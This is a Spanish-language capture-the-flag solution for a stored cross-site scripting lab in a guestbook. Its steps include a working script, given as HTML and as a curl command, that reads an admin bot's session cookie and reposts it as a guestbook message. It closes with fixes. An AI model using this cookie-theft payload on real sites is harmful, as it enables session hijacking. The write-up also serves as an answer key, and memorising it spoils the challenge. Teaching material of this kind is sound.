# Solución: XSS: GuestBook Exploit

## Vulnerabilidad

Cross-site scripting almacenado (CWE-79). El libro de visitas guarda cada mensaje y lo inserta en la
página sin escapar el HTML. Un `<script>` en un mensaje se ejecuta en el navegador de todos los que
abren la página, incluido el del bot administrador: un Chromium sin ventana que, cada vez que llega un
mensaje nuevo, abre el libro de visitas durante unos 10 segundos con una cookie de sesión `session=...`
cuyo valor es la flag. La cookie no es `HttpOnly`, así que `document.cookie` la lee.

## Herramientas

Navegador (o `curl`).

## Pasos

1. Comprueba la inyección: publica `<b>prueba</b>` y verás el texto en negrita; publica
   `<script>alert(1)</script>` y se ejecuta al cargar la página.
2. El laboratorio no tiene salida a internet, así que no sirve mandar la cookie a un servidor tuyo. En
   su lugar, haz que el navegador del administrador la publique como un mensaje nuevo del propio libro
   de visitas:

   ```html
   <script>
   fetch('/post', {method: 'POST',
     headers: {'Content-Type': 'application/x-www-form-urlencoded'},
     body: 'message=' + encodeURIComponent('cookie: ' + document.cookie)});
   </script>
   ```

   Con `curl`:

   ```bash
   curl http://<IP>/post --data-urlencode "message=<script>fetch('/post',{method:'POST',headers:{'Content-Type':'application/x-www-form-urlencoded'},body:'message='+encodeURIComponent('cookie: '+document.cookie)})</script>"
   ```

3. Tu mensaje nuevo hace que el bot visite la página. Su navegador ejecuta el script y publica un
   mensaje `cookie: session=CTF{...}`. Recarga el libro de visitas unos segundos después y léelo:
   el valor de la cookie `session` es la flag. (El script también se ejecuta en tu navegador y publica
   tu propia cookie, que está vacía: el mensaje bueno es el que trae `session=`.)

## La flag

Cambia en cada instancia: tiene la forma `CTF{..._<16 caracteres hexadecimales>}`. Es el valor de la
cookie `session` del administrador.

## Cómo se corrige

Escapar toda salida HTML (`html.escape`), añadir una Content-Security-Policy que bloquee scripts en
línea y marcar las cookies de sesión como `HttpOnly` (así `document.cookie` no las lee).
